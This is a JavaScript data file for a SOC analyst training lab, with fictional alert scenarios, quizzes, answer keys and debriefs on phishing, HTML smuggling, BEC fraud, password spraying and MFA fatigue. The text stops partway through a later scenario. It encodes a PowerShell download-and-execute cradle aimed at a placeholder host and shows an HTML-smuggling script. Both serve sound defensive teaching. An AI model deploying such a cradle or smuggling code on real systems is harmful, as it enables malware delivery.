// SOC Alert Training Lab: fictional alert scenarios, scoring and progress helpers.
// Pure data and logic (no DOM), so the page and the tests share it.
//
// Every name, domain, IP address and log line below is made up. IPs come from the documentation ranges
// (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24) or private ranges; domains end in .example;
// ASNs come from the documentation range AS64496–AS64511 (RFC 5398).

export const TRAINING_CATEGORIES = [
  { id: "phishing", name: "Phishing" },
  { id: "identity", name: "Identity" },
  { id: "endpoint", name: "Endpoint" },
  { id: "network", name: "Network" },
  { id: "cloud", name: "Cloud" },
];

export const DIFFICULTY = { 1: "Easy", 2: "Medium", 3: "Hard" };

export const VERDICTS = {
  tp: "True positive",
  fp: "False positive",
  btp: "Benign true positive",
};

// The verdict question uses the same three options in every scenario.
const VERDICT_OPTIONS = [
  { id: "tp", text: "True positive: malicious or unauthorised activity that needs a response" },
  { id: "btp", text: "Benign true positive: the rule fired on real activity, but it is authorised and expected" },
  { id: "fp", text: "False positive: the thing the alert suspects did not happen" },
];

function verdictQuestion(answer, explanation) {
  return { id: "verdict", type: "single", prompt: "What is your verdict?", options: VERDICT_OPTIONS, answer: [answer], explanation };
}

const opts = (...texts) => texts.map((text, i) => ({ id: "abcdefgh"[i], text }));

// UTF-16LE + base64, the encoding PowerShell's -EncodedCommand expects. Works in Node and the browser.
function utf16b64(s) {
  let bin = "";
  for (let i = 0; i < s.length; i++) bin += String.fromCharCode(s.charCodeAt(i) & 255, s.charCodeAt(i) >> 8);
  return btoa(bin);
}

// Deterministic pseudo-random base32 labels for the DNS tunnelling sample (same output every load).
function dnsTunnelLines() {
  let seed = 20261211;
  const rnd = () => {
    seed = (seed * 1103515245 + 12345) % 2147483648;
    return seed / 2147483648;
  };
  const alphabet = "abcdefghijklmnopqrstuvwxyz234567";
  const label = (n) => Array.from({ length: n }, () => alphabet[Math.floor(rnd() * 32)]).join("");
  const out = [];
  let ms = 114;
  for (let i = 0; i < 12; i++) {
    ms += 180 + Math.floor(rnd() * 140);
    const sec = Math.floor(ms / 1000);
    const t = `2026-12-11T15:20:${String(sec).padStart(2, "0")}.${String(ms % 1000).padStart(3, "0")}Z`;
    const seq = String(4410 + i).padStart(5, "0");
    out.push(`${t} client=10.30.8.21 type=TXT query=${seq}.${label(63)}.${label(52 + Math.floor(rnd() * 11))}.r.qx-relay.example rcode=NOERROR answer_bytes=${180 + Math.floor(rnd() * 60)}`);
    if (i === 5) out.push(`2026-12-11T15:20:${String(sec).padStart(2, "0")}.${String((ms + 40) % 1000).padStart(3, "0")}Z client=10.30.8.40 type=A query=intranet.harbourline.example rcode=NOERROR answer_bytes=16`);
  }
  return out.join("\n");
}

const MACRO_CRADLE = utf16b64("IEX (New-Object Net.WebClient).DownloadString('http://cdn-docsync.example/a.ps1')");

export const SCENARIOS = [
  // ---------------------------------------------------------------- PHISHING
  {
    id: "phish-credential-harvest",
    title: "Clicked link: bonus letter on a look-alike sign-in page",
    category: "phishing",
    difficulty: 1,
    minutes: 4,
    verdict: "tp",
    alert: {
      rule: "User clicked a URL that was later classified as phishing",
      severity: "high",
      host: "HL-LT-0457 (10.20.14.57)",
      user: "maya.oconnell@harbourline.example",
      time: "2026-12-14 09:41 UTC",
      source: "Email security + web proxy",
    },
    brief: "The email gateway re-scanned a delivered message and reclassified its link as phishing. The proxy shows one user visited it. Decide whether her account is at risk and what to do.",
    evidence: [
      {
        label: "Email headers",
        kind: "email",
        tool: "email-header-analyzer",
        content: String.raw`Received: from mail.docshare-notify.example (mail.docshare-notify.example [198.51.100.25])
	by mx1.harbourline.example with ESMTPS id 4XyZ9q1kLm
	for <maya.oconnell@harbourline.example>; Mon, 14 Dec 2026 09:31:07 +0000
Authentication-Results: mx1.harbourline.example;
	spf=pass (sender IP is 198.51.100.25) smtp.mailfrom=docshare-notify.example;
	dkim=none (message not signed);
	dmarc=none action=none header.from=docshare-notify.example
From: "Harbourline HR via DocShare" <no-reply@docshare-notify.example>
Reply-To: hr-documents@mailbox-free.example
To: maya.oconnell@harbourline.example
Subject: Action required: Q4 bonus letter shared with you
Date: Mon, 14 Dec 2026 09:31:02 +0000
Message-ID: <20261214093102.77120@docshare-notify.example>
MIME-Version: 1.0
Content-Type: text/html; charset="utf-8"`,
      },
      {
        label: "Email body (rendered text, link target in brackets)",
        kind: "email",
        content: String.raw`Hi Maya,

HR has shared your Q4 bonus letter with you. The document expires in 24 hours.

    [ View document ]  -> https://harbourline-sso.example/auth/login.php?doc=Q4-bonus&u=bWF5YS5vY29ubmVsbA==

Harbourline People Team`,
      },
      {
        label: "Web proxy log",
        kind: "log",
        tool: "ioc-extractor",
        content: String.raw`2026-12-14T09:38:12Z 10.20.14.57 maya.oconnell GET  https://harbourline-sso.example/auth/login.php?doc=Q4-bonus&u=bWF5YS5vY29ubmVsbA== 200 text/html 18342 category="Newly registered domain" action=allowed
2026-12-14T09:38:13Z 10.20.14.57 maya.oconnell GET  https://harbourline-sso.example/auth/assets/logo.png 200 image/png 4410 category="Newly registered domain" action=allowed
2026-12-14T09:39:02Z 10.20.14.57 maya.oconnell POST https://harbourline-sso.example/auth/verify.php 302 - 0 category="Newly registered domain" action=allowed
2026-12-14T09:39:03Z 10.20.14.57 maya.oconnell GET  https://www.harbourline.example/ 200 text/html 30122 category="Business" action=allowed`,
      },
      {
        label: "Sign-in log for the user (SigninLogs)",
        kind: "log",
        tool: "entra-signin-errors",
        content: String.raw`TimeGenerated         IPAddress      Location  ResultType  ResultDescription                                      ClientAppUsed
2026-12-14T08:12:44Z  192.0.2.10     GB        0           (success, MFA satisfied)                               Browser
2026-12-14T09:44:51Z  203.0.113.66   NL        50074       Strong Authentication is required.                     Browser
2026-12-14T09:45:30Z  203.0.113.66   NL        500121      Authentication failed during strong authentication request.  Browser
2026-12-14T09:46:02Z  203.0.113.66   NL        50074       Strong Authentication is required.                     Browser
2026-12-14T09:46:40Z  203.0.113.66   NL        500121      Authentication failed during strong authentication request.  Browser`,
      },
    ],
    questions: [
      verdictQuestion("tp", "The user visited a newly registered look-alike domain, POSTed to it, and minutes later someone else signed in from a new IP with her correct password. That is a real credential compromise, even though MFA held."),
      {
        id: "50074",
        type: "single",
        prompt: "What do the 50074 results from 203.0.113.66 tell you?",
        options: opts(
          "The attacker typed the right password; the sign-in stopped at the MFA step",
          "The attacker typed a wrong password",
          "The account was locked by smart lockout",
          "The sign-in was blocked because the IP is on a deny list",
        ),
        answer: ["a"],
        explanation: "50074 (Strong Authentication is required) comes after the first factor has been accepted and MFA is still needed. A wrong password would show 50126. So the password is known to the attacker; the 500121 rows show the MFA step then failed.",
      },
      {
        id: "submitted",
        type: "multi",
        prompt: "Which evidence shows that credentials were actually submitted and used? (Select all that apply.)",
        options: opts(
          "The POST to /auth/verify.php followed by a redirect to the real company site",
          "A sign-in attempt with the correct password from a new IP about six minutes later",
          "spf=pass in the Authentication-Results header",
          "The message was delivered to the Inbox",
        ),
        answer: ["a", "b"],
        explanation: "A form POST to the phishing page, then a bounce to the real site, is the classic 'thanks, now go away' pattern of a credential harvester. The 50074 from 203.0.113.66 confirms the password works. SPF pass only says 198.51.100.25 may send for docshare-notify.example, a domain the attacker controls; delivery to the Inbox says nothing about a click.",
      },
      {
        id: "attack",
        type: "single",
        prompt: "Which ATT&CK technique best describes how this attack was delivered?",
        options: opts("T1566.002 Spearphishing Link", "T1566.001 Spearphishing Attachment", "T1110.003 Password Spraying", "T1204.002 Malicious File"),
        answer: ["a"],
        explanation: "The email carried a link to a credential-harvesting page, which is T1566.002. There was no attachment, no spraying across accounts and no file executed.",
      },
      {
        id: "next",
        type: "single",
        prompt: "What is the right next step?",
        options: opts(
          "Reset her password, revoke her sessions, check her MFA methods and mailbox rules, block the domain and purge the email from every mailbox",
          "Block the sender address and close: MFA stopped the attacker",
          "Delete the email from her mailbox only",
          "Re-image her laptop",
        ),
        answer: ["a"],
        explanation: "The password is burned, so reset it and revoke sessions. Check that no new MFA method or inbox rule was added, block the phishing domain, and pull the same message from other mailboxes in case others clicked. MFA holding today does not make the password safe; a laptop re-image does nothing here because nothing ran on the endpoint.",
      },
    ],
    tools: ["email-header-analyzer", "url-unwrapper", "decoder", "entra-signin-errors", "ioc-extractor", "defang"],
    attack: ["T1566.002", "T1078.004"],
    debrief: {
      summary: "A credential-harvest email from an attacker-owned domain (docshare-notify.example) linked to a look-alike sign-in page (harbourline-sso.example). Maya opened it, submitted her password, and about six minutes later the attacker tried it from 203.0.113.66. The password was correct (50074) but MFA was not approved (500121).",
      evidence: [
        "SPF passes for the sender's own domain; DKIM none and DMARC none. Authentication passing never proves the sender is trustworthy.",
        "The u= parameter is base64 of her username, so the page was pre-filled for her.",
        "Proxy: GET then POST to the look-alike page, then a redirect to the real site.",
        "SigninLogs: 50074 then 500121 from a new country, minutes after the POST.",
      ],
      containment: [
        "Reset the password and revoke all sessions and refresh tokens.",
        "Check MFA methods, inbox rules and forwarding for changes since 09:39.",
        "Block harbourline-sso.example and docshare-notify.example; purge the message from all mailboxes and check who else clicked.",
        "Tell the user what happened and why MFA prompts she did not start must be denied and reported.",
      ],
    },
  },
  {
    id: "phish-html-smuggling",
    title: "Remittance advice: HTML attachment that builds a ZIP",
    category: "phishing",
    difficulty: 2,
    minutes: 5,
    verdict: "tp",
    alert: {
      rule: "Script host launched a file from inside a ZIP archive",
      severity: "high",
      host: "HL-WS-0219 (10.20.21.19)",
      user: "HARBOURLINE\\pete.morrow",
      time: "2026-12-09 14:02 UTC",
      source: "EDR",
    },
    brief: "The email gateway scanned the attachment and found nothing. Twenty seconds after the user opened it, EDR saw a script run from a ZIP. Work out how the file got past the gateway.",
    evidence: [
      {
        label: "Email summary",
        kind: "email",
        content: String.raw`From:        "Accounts Payable" <ap@northgate-freight.example>
To:          pete.morrow@harbourline.example
Subject:     Remittance advice 8812
Received:    2026-12-09 13:58:40 UTC
Attachment:  Remittance_8812.html (6.1 KB, text/html)
Verdict:     Delivered to Inbox; attachment scan: no executable content found`,
      },
      {
        label: "Remittance_8812.html (excerpt)",
        kind: "text",
        content: String.raw`<html><body onload="go()">
<p>Loading your document, please wait…</p>
<script>
  var d = "UEsDBBQAAAAIAH1bh1k...";   // about 4 KB of base64, shortened here
  function go() {
    var b = atob(d), u = new Uint8Array(b.length);
    for (var i = 0; i < b.length; i++) u[i] = b.charCodeAt(i);
    var f = new Blob([u], { type: "application/zip" });
    var a = document.createElement("a");
    a.href = URL.createObjectURL(f);
    a.download = "Remittance_8812.zip";
    document.body.appendChild(a);
    a.click();
  }
</script>
</body></html>`,
      },
      {
        label: "EDR process and file timeline",
        kind: "process",
        tool: "timeline-builder",
        content: String.raw`2026-12-09 14:02:11  OUTLOOK.EXE (PID 5120)
                       └─ msedge.exe  "C:\Users\pmorrow\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\Q1W2E3R4\Remittance_8812.html"
2026-12-09 14:02:19  FileCreated  C:\Users\pmorrow\Downloads\Remittance_8812.zip   (by msedge.exe)
2026-12-09 14:02:41  explorer.exe (PID 4120)
                       └─ wscript.exe  "C:\Windows\System32\WScript.exe" "C:\Users\pmorrow\AppData\Local\Temp\Temp1_Remittance_8812.zip\Remittance_8812.js"
2026-12-09 14:02:43  NetworkConnect  wscript.exe -> 198.51.100.61:443  (files.northgate-cdn.example)
2026-12-09 14:02:45  FileCreated  C:\Users\pmorrow\AppData\Roaming\rdx\upd.dll   (by wscript.exe)`,
      },
    ],
    questions: [
      verdictQuestion("tp", "A script from an emailed archive ran, reached out to an external host and dropped a DLL. That is malware execution, not a misfire."),
      {
        id: "magic",
        type: "single",
        prompt: "The base64 blob starts with \"UEsDB\". What file type does that point to?",
        options: opts("ZIP archive", "Windows executable (PE)", "PDF document", "Plain text"),
        answer: ["a"],
        explanation: "\"UEsDB\" is base64 for the bytes 50 4B 03 04 (\"PK\\x03\\x04\"), the ZIP local file header. A PE file would start \"TVq\" (MZ), a PDF \"JVBER\" (%PDF).",
      },
      {
        id: "attack",
        type: "single",
        prompt: "Which ATT&CK technique describes how the ZIP got past the email gateway?",
        options: opts("T1027.006 HTML Smuggling", "T1566.002 Spearphishing Link", "T1218.005 Mshta", "T1059.001 PowerShell"),
        answer: ["a"],
        explanation: "HTML smuggling (T1027.006) hides a payload inside HTML/JavaScript and rebuilds it in the browser with a Blob and a download link. The delivery itself is T1566.001 (attachment), and the .js run by wscript.exe is T1059.007.",
      },
      {
        id: "why",
        type: "single",
        prompt: "Why did the attachment scan say 'no executable content found'?",
        options: opts(
          "The ZIP only exists after the browser decodes the base64 and saves it; the gateway saw an HTML file with text in it",
          "The attachment was encrypted with a password",
          "The gateway does not scan HTML files at all",
          "The ZIP was downloaded from files.northgate-cdn.example",
        ),
        answer: ["a"],
        explanation: "The payload crossed the gateway as a string inside a script. It is assembled on the endpoint, so the gateway never saw a .zip or a .js file. The network connection to files.northgate-cdn.example happened later, from wscript.exe.",
      },
      {
        id: "next",
        type: "multi",
        prompt: "Which actions should you take now? (Select all that apply.)",
        options: opts(
          "Isolate HL-WS-0219 with EDR and collect upd.dll and the .js",
          "Find and purge every copy of the email from other mailboxes, and check who else opened it",
          "Block northgate-cdn.example and 198.51.100.61",
          "Ask the user to delete the ZIP from Downloads and close the alert",
        ),
        answer: ["a", "b", "c"],
        explanation: "The host ran a script that reached out and dropped a DLL, so contain it first and keep the files for analysis. Other recipients may have the same email, and the download host should be blocked. Deleting the ZIP does nothing about what has already run.",
      },
    ],
    tools: ["html-link-inspector", "decoder", "file-inspector", "ioc-extractor", "lolbin-explainer", "timeline-builder"],
    attack: ["T1566.001", "T1027.006", "T1059.007", "T1105"],
    debrief: {
      summary: "An HTML attachment carried a ZIP as base64 inside JavaScript. When opened, the browser rebuilt and saved the ZIP (HTML smuggling). The user opened the .js inside it, which Windows ran with wscript.exe; it contacted files.northgate-cdn.example and dropped upd.dll.",
      evidence: [
        "\"UEsDB\" = base64 of the ZIP header; Blob + a.download = in-browser file creation.",
        "Explorer extracting to Temp1_Remittance_8812.zip shows the user double-clicked the .js inside the archive.",
        "wscript.exe making a network connection and writing a DLL to AppData\\Roaming.",
      ],
      containment: [
        "Isolate the host; collect upd.dll, the .js and the HTML for analysis.",
        "Purge the email from all mailboxes; search for Remittance_8812.html across the estate.",
        "Block the sender domain, the download domain and IP; hunt for upd.dll and the rdx folder on other hosts.",
        "Longer term: change the default handler for .js/.vbs files to Notepad and consider blocking HTML attachments from external senders.",
      ],
    },
  },
  {
    id: "phish-bec-bank-change",
    title: "Supplier asks to change bank details before the payment run",
    category: "phishing",
    difficulty: 2,
    minutes: 4,
    verdict: "tp",
    alert: {
      rule: "User-reported message",
      severity: "low",
      host: "Mailbox",
      user: "leah.danjuma@harbourline.example (Accounts payable)",
      time: "2026-12-10 15:22 UTC",
      source: "Report message button",
    },
    brief: "Accounts payable reported an email from a long-standing supplier. There is no link and no attachment. Decide if it is genuine.",
    evidence: [
      {
        label: "Headers of the reported email",
        kind: "email",
        tool: "email-header-analyzer",
        content: String.raw`Received: from mail.meridlan-supplies.example (mail.meridlan-supplies.example [203.0.113.24])
	by mx1.harbourline.example with ESMTPS id 7Hq2Lm0xPa
	for <leah.danjuma@harbourline.example>; Thu, 10 Dec 2026 15:04:51 +0000
Authentication-Results: mx1.harbourline.example;
	spf=pass (sender IP is 203.0.113.24) smtp.mailfrom=meridlan-supplies.example;
	dkim=pass header.d=meridlan-supplies.example;
	dmarc=pass action=none header.from=meridlan-supplies.example
From: "Sanjay Okafor" <sanjay.okafor@meridlan-supplies.example>
To: leah.danjuma@harbourline.example
Subject: RE: Invoice MS-44821 - updated remittance details
Date: Thu, 10 Dec 2026 15:04:47 +0000
Message-ID: <a81f2c90-4be1@meridlan-supplies.example>`,
      },
      {
        label: "Email body",
        kind: "email",
        content: String.raw`Hi Leah,

Following our year-end audit our bank has changed. Please update our details
before tomorrow's payment run so invoice MS-44821 (GBP 48,920.00) is not delayed.

  Account name:  Meridian Supplies Ltd
  IBAN:          XX00 TEST 0000 0000 0000 00   (sample value)

I'm in audit meetings all day so please confirm by email only.

Kind regards,
Sanjay Okafor
Credit Control, Meridian Supplies`,
      },
      {
        label: "Headers of a genuine email from the same supplier (last month)",
        kind: "email",
        content: String.raw`Received: from mail.meridian-supplies.example (mail.meridian-supplies.example [192.0.2.80])
	by mx1.harbourline.example; Tue, 17 Nov 2026 10:12:09 +0000
Authentication-Results: mx1.harbourline.example;
	spf=pass smtp.mailfrom=meridian-supplies.example;
	dkim=pass header.d=meridian-supplies.example;
	dmarc=pass header.from=meridian-supplies.example
From: "Sanjay Okafor" <sanjay.okafor@meridian-supplies.example>
Subject: Invoice MS-44821`,
      },
      {
        label: "Domain registration lookup",
        kind: "text",
        content: String.raw`meridlan-supplies.example    created 2026-12-06 (4 days before the email), registrant hidden by privacy service, MX record added 2026-12-07
meridian-supplies.example    created 2014-03-02`,
      },
    ],
    questions: [
      verdictQuestion("tp", "A brand-new look-alike domain asking to change bank details before a payment run, with pressure and 'email only', is business email compromise. It is fraud even with no malware involved."),
      {
        id: "auth",
        type: "single",
        prompt: "SPF, DKIM and DMARC all pass. Why does that not clear the email?",
        options: opts(
          "They only prove the mail really came from the domain in the From address, and the attacker owns that look-alike domain",
          "DMARC pass means the domain is on an allow list",
          "They passed because the real supplier's mailbox is compromised",
          "They cannot pass for external senders, so the header is forged",
        ),
        answer: ["a"],
        explanation: "Authentication proves alignment with the domain shown, not that the domain is the one you think. Anyone can register meridlan-supplies.example and set up SPF, DKIM and DMARC for it. The genuine thread came from meridian-supplies.example.",
      },
      {
        id: "tell",
        type: "single",
        prompt: "Which detail gives the fraud away most clearly?",
        options: opts(
          "The sending domain is meridlan-supplies.example (l instead of i), registered four days earlier",
          "The email mentions a real invoice number",
          "The email arrived during business hours",
          "DKIM is present",
        ),
        answer: ["a"],
        explanation: "The domain swaps one letter and is days old. Real invoice numbers are easy for attackers to get (from a compromised supplier mailbox or a reused thread), so they do not prove anything.",
      },
      {
        id: "attack",
        type: "single",
        prompt: "Which ATT&CK technique fits this fraud attempt best?",
        options: opts("T1656 Impersonation", "T1566.001 Spearphishing Attachment", "T1566.002 Spearphishing Link", "T1114.003 Email Forwarding Rule"),
        answer: ["a"],
        explanation: "T1656 Impersonation covers pretending to be a trusted party, including business email compromise for financial fraud. There is no attachment or link, and no forwarding rule in this evidence.",
      },
      {
        id: "next",
        type: "multi",
        prompt: "What should happen next? (Select all that apply.)",
        options: opts(
          "Hold the bank change and call the supplier on a phone number already on file, not one from the email",
          "Block meridlan-supplies.example and search for other mail from it",
          "Let the real supplier know their name is being used",
          "Reply to the email asking Sanjay to confirm the new details",
        ),
        answer: ["a", "b", "c"],
        explanation: "Verify out of band using contact details you already had. Block the domain and check whether other staff received similar requests. Telling the real supplier helps them warn other customers. Replying goes straight to the attacker, who will happily confirm.",
      },
    ],
    tools: ["email-header-analyzer", "lookalike-domains", "homoglyph-checker", "spf-dmarc-checker", "incident-note-builder"],
    attack: ["T1656", "T1583.001"],
    debrief: {
      summary: "Business email compromise using a look-alike domain (meridlan vs meridian) registered four days earlier. The attacker posed as a known supplier contact and asked accounts payable to change bank details before a large payment, blocking phone contact.",
      evidence: [
        "Look-alike sending domain; all authentication passes for that domain.",
        "Domain created days before the email; the genuine supplier domain is years old.",
        "Classic BEC pressure: urgency, a real-looking invoice, 'email only'.",
      ],
      containment: [
        "Stop the bank detail change; confirm with the supplier by phone using known details.",
        "Block the domain; search mail logs for anything else from it or with similar subjects.",
        "If any payment already went out, finance should contact the bank immediately to try a recall.",
        "Remind finance staff of the call-back rule for any bank detail change.",
      ],
    },
  },

  // ---------------------------------------------------------------- IDENTITY
  {
    id: "id-password-spray",
    title: "Thirty-eight accounts, one IP, one success",
    category: "identity",
    difficulty: 1,
    minutes: 4,
    verdict: "tp",
    alert: {
      rule: "Password spray: many accounts from one IP",
      severity: "medium",
      host: "Cloud identity provider",
      user: "38 accounts",
      time: "2026-12-03 03:10–03:52 UTC",
      source: "SIEM correlation on SigninLogs",
    },
    brief: "One IP tried a handful of passwords against many accounts overnight. Most attempts failed. Find out whether any worked and what happened next.",
    evidence: [
      {
        label: "Summary query and result",
        kind: "kql",
        content: String.raw`SigninLogs
| where TimeGenerated between (datetime(2026-12-03 03:00) .. datetime(2026-12-03 04:00))
| where IPAddress == "203.0.113.77"
| summarize Attempts = count(), Users = dcount(UserPrincipalName) by IPAddress, ClientAppUsed, ResultType

IPAddress     ClientAppUsed        ResultType  Attempts  Users
203.0.113.77  Authenticated SMTP   50126       71        38
203.0.113.77  Authenticated SMTP   50034       6         6
203.0.113.77  Authenticated SMTP   50053       3         1
203.0.113.77  Authenticated SMTP   0           1         1`,
      },
      {
        label: "Sign-in rows of interest",
        kind: "log",
        tool: "entra-signin-errors",
        content: String.raw`TimeGenerated         UserPrincipalName                  IPAddress     ClientAppUsed       ResultType  AuthenticationRequirement   ConditionalAccessStatus
2026-12-03T03:12:40Z  claire.dubois@harbourline.example  203.0.113.77  Authenticated SMTP  50126       singleFactorAuthentication  notApplied
2026-12-03T03:13:02Z  former.intern@harbourline.example  203.0.113.77  Authenticated SMTP  50034       singleFactorAuthentication  notApplied
2026-12-03T03:27:15Z  ben.ashworth@harbourline.example   203.0.113.77  Authenticated SMTP  50053       singleFactorAuthentication  notApplied
2026-12-03T03:41:09Z  omar.haddad@harbourline.example    203.0.113.77  Authenticated SMTP  0           singleFactorAuthentication  notApplied`,
      },
      {
        label: "Message trace for omar.haddad",
        kind: "log",
        content: String.raw`Sender                           Recipients  Subject                          Received (UTC)        Submission
omar.haddad@harbourline.example  412 ext.    Payment overdue - see attached   2026-12-03 03:45-04:10  SMTP AUTH from 203.0.113.77`,
      },
    ],
    questions: [
      verdictQuestion("tp", "A low-and-slow spray across 38 accounts got one correct password, and that account immediately sent 412 external emails. The account is compromised."),
      {
        id: "attack",
        type: "single",
        prompt: "Which ATT&CK technique is this?",
        options: opts("T1110.003 Password Spraying", "T1110.001 Password Guessing", "T1110.004 Credential Stuffing", "T1621 Multi-Factor Authentication Request Generation"),
        answer: ["a"],
        explanation: "Spraying tries a few common passwords across many accounts to stay under lockout limits. Guessing (T1110.001) hammers one account with many passwords; stuffing (T1110.004) replays known username/password pairs from breaches.",
      },
      {
        id: "codes",
        type: "single",
        prompt: "What does ResultType 50034 for former.intern tell you?",
        options: opts(
          "That user does not exist in the directory, so the attacker's username list is partly guessed or out of date",
          "The password was right but MFA was required",
          "The account is locked out",
          "The sign-in was blocked by Conditional Access",
        ),
        answer: ["a"],
        explanation: "50034 means the user account does not exist in the directory. 50126 is a wrong username or password, 50053 is a locked account (or a sign-in blocked as malicious), and 0 is success.",
      },
      {
        id: "mfa",
        type: "single",
        prompt: "Why did MFA not stop the successful sign-in?",
        options: opts(
          "SMTP AUTH is a legacy basic-auth protocol that cannot prompt for MFA, and no Conditional Access policy blocked it",
          "The attacker approved the MFA prompt",
          "omar.haddad has no password",
          "MFA only applies inside the office network",
        ),
        answer: ["a"],
        explanation: "The rows show singleFactorAuthentication and notApplied over Authenticated SMTP. Legacy protocols that send a username and password cannot handle an MFA challenge, which is exactly why sprays target them. Blocking legacy authentication closes this gap.",
      },
      {
        id: "next",
        type: "multi",
        prompt: "Which containment steps are right? (Select all that apply.)",
        options: opts(
          "Reset omar.haddad's password and revoke his sessions",
          "Block legacy authentication with Conditional Access and turn off SMTP AUTH where it is not needed",
          "Check omar.haddad's mailbox for new rules and stop the outbound spam",
          "Force a password reset on all 38 targeted accounts right now",
        ),
        answer: ["a", "b", "c"],
        explanation: "Act on the account where the spray worked and close the door it used. The 50126 failures mean those passwords were wrong; a mass reset adds disruption without evidence. Do look at ben.ashworth (locked) and consider weak-password checks across the list.",
      },
    ],
    tools: ["entra-signin-errors", "hunt-query-generator", "triage-playbooks", "ioc-extractor"],
    attack: ["T1110.003", "T1078.004"],
    debrief: {
      summary: "203.0.113.77 sprayed passwords at 38 accounts over Authenticated SMTP. One account, omar.haddad, used a guessable password; legacy auth meant no MFA. The attacker then used it to send 412 phishing emails.",
      evidence: [
        "One IP, many users, one or two attempts each: spray, not brute force.",
        "50034 rows: the attacker's list includes accounts that do not exist.",
        "Success with singleFactorAuthentication / notApplied over a legacy protocol.",
        "Message trace: outbound spam from the compromised account straight after the success.",
      ],
      containment: [
        "Reset the password and revoke sessions for omar.haddad; check inbox rules and sent items.",
        "Block legacy authentication tenant-wide; disable SMTP AUTH per mailbox where not needed.",
        "Block the source IP and notify recipients of the spam if it went to partners.",
        "Turn on banned-password checks so seasonal passwords like 'Winter2026!' cannot be set.",
      ],
    },
  },
  {
    id: "id-mfa-fatigue",
    title: "Eleven MFA denials at 2 a.m., then an approval",
    category: "identity",
    difficulty: 2,
    minutes: 5,
    verdict: "tp",
    alert: {
      rule: "Multiple MFA denials followed by a successful sign-in",
      severity: "high",
      host: "Cloud identity provider",
      user: "graham.ellis@harbourline.example",
      time: "2026-12-17 01:58–02:09 UTC",
      source: "Identity protection",
    },
    brief: "A user denied a run of MFA prompts in the middle of the night, then one was approved. Decide what happened and what the attacker did with the access.",
    evidence: [
      {
        label: "Sign-in log",
        kind: "log",
        tool: "entra-signin-errors",
        content: String.raw`TimeGenerated         IPAddress       Location  ResultType  AuthenticationDetails
2026-12-17T01:58:02Z  198.51.100.140  BR        500121      MFA denied; user declined the authentication
2026-12-17T01:58:49Z  198.51.100.140  BR        500121      MFA denied; user declined the authentication
2026-12-17T01:59:37Z  198.51.100.140  BR        500121      MFA denied; user declined the authentication
   ... 8 more rows like these between 02:00 and 02:08 ...
2026-12-17T02:09:37Z  198.51.100.140  BR        0           MFA successfully completed (mobile app notification)`,
      },
      {
        label: "Audit log after the sign-in",
        kind: "log",
        content: String.raw`TimeGenerated         ActivityDisplayName              InitiatedBy                        IPAddress       Detail
2026-12-17T02:12:05Z  User registered security info    graham.ellis@harbourline.example   198.51.100.140  Method: Authenticator app, device name "android-7f3a"`,
      },
      {
        label: "Mailbox audit (OfficeActivity)",
        kind: "log",
        content: String.raw`TimeGenerated         Operation     UserId                             ClientIP        Parameters
2026-12-17T02:20:44Z  New-InboxRule graham.ellis@harbourline.example   198.51.100.140  Name="." SubjectOrBodyContainsWords="invoice;payment;wire" MoveToFolder="RSS Subscriptions" MarkAsRead=True`,
      },
      {
        label: "Help desk note, 08:05",
        kind: "text",
        content: "Graham says his phone kept buzzing overnight with sign-in requests. After a while he pressed Approve so it would stop and went back to sleep.",
      },
    ],
    questions: [
      verdictQuestion("tp", "The attacker already had the password (each prompt means the first factor passed), spammed push requests until the user approved one, then added their own MFA method and a mail-hiding rule."),
      {
        id: "attack",
        type: "single",
        prompt: "Which ATT&CK technique is the burst of push prompts?",
        options: opts("T1621 Multi-Factor Authentication Request Generation", "T1110.003 Password Spraying", "T1539 Steal Web Session Cookie", "T1557 Adversary-in-the-Middle"),
        answer: ["a"],
        explanation: "Repeatedly triggering MFA requests until the user gives in is T1621 (often called MFA fatigue or push bombing). It needs the correct password first, so the password is compromised too.",
      },
      {
        id: "after",
        type: "multi",
        prompt: "Which actions after the approval must you undo? (Select all that apply.)",
        options: opts(
          "The new Authenticator registration on device \"android-7f3a\"",
          "The inbox rule named \".\" that hides invoice and payment mail",
          "The eleven declined prompts",
          "Graham's sign-in from the office the previous afternoon",
        ),
        answer: ["a", "b"],
        explanation: "The new MFA method gives the attacker their own second factor, so a password reset alone would not lock them out. The rule hides replies about payments, a common setup for invoice fraud. The declined prompts were blocked attempts; the office sign-in is normal.",
      },
      {
        id: "techniques",
        type: "multi",
        prompt: "Which ATT&CK techniques match those two follow-on actions? (Select all that apply.)",
        options: opts("T1098.005 Device Registration", "T1564.008 Email Hiding Rules", "T1114.003 Email Forwarding Rule", "T1136.001 Local Account"),
        answer: ["a", "b"],
        explanation: "Registering an attacker-controlled device as an MFA method is T1098.005. A rule that moves mail out of sight is T1564.008. This rule moves mail but does not forward it, so T1114.003 does not apply, and no local account was created.",
      },
      {
        id: "next",
        type: "single",
        prompt: "What is the best first containment step?",
        options: opts(
          "Revoke sessions, reset the password, remove the attacker's Authenticator method and delete the rule, then review mail read or sent since 02:09",
          "Reset the password only",
          "Tell Graham to deny prompts in future and close the ticket",
          "Block 198.51.100.140 and close the ticket",
        ),
        answer: ["a"],
        explanation: "The attacker holds the password, a live session and their own MFA method. All three must go, then check what they did in the mailbox. Blocking one IP is easy to get around.",
      },
    ],
    tools: ["entra-signin-errors", "triage-playbooks", "hunt-query-generator", "timeline-builder", "incident-note-builder"],
    attack: ["T1621", "T1078.004", "T1098.005", "T1564.008"],
    debrief: {
      summary: "An attacker with Graham's password sent push prompts from 198.51.100.140 until he approved one at 02:09. They registered their own Authenticator app at 02:12 and created a hidden inbox rule at 02:20 to catch payment conversations.",
      evidence: [
        "500121 'user declined' rows, all from one foreign IP at night, then success.",
        "Security info registration from the same IP minutes later.",
        "Inbox rule with a one-character name, payment keywords and MarkAsRead.",
        "The user's own account of approving to stop the noise.",
      ],
      containment: [
        "Revoke sessions, reset the password, remove the new MFA method, delete the rule.",
        "Review MailItemsAccessed and sent items for the attacker's session.",
        "Use number matching and show location in push prompts so blind approval is harder.",
        "Find where the password leaked (phishing, reuse) and check for the same IP on other accounts.",
      ],
    },
  },
  {
    id: "id-impossible-travel-vpn",
    title: "London to Frankfurt in eighteen minutes",
    category: "identity",
    difficulty: 1,
    minutes: 3,
    verdict: "fp",
    alert: {
      rule: "Impossible travel activity",
      severity: "medium",
      host: "Cloud identity provider",
      user: "ines.carvalho@harbourline.example",
      time: "2026-12-15 10:22 UTC",
      source: "Cloud app security",
    },
    brief: "Two successful sign-ins, two countries, eighteen minutes apart. Before you call it account takeover, check where the second IP comes from.",
    evidence: [
      {
        label: "Sign-in log",
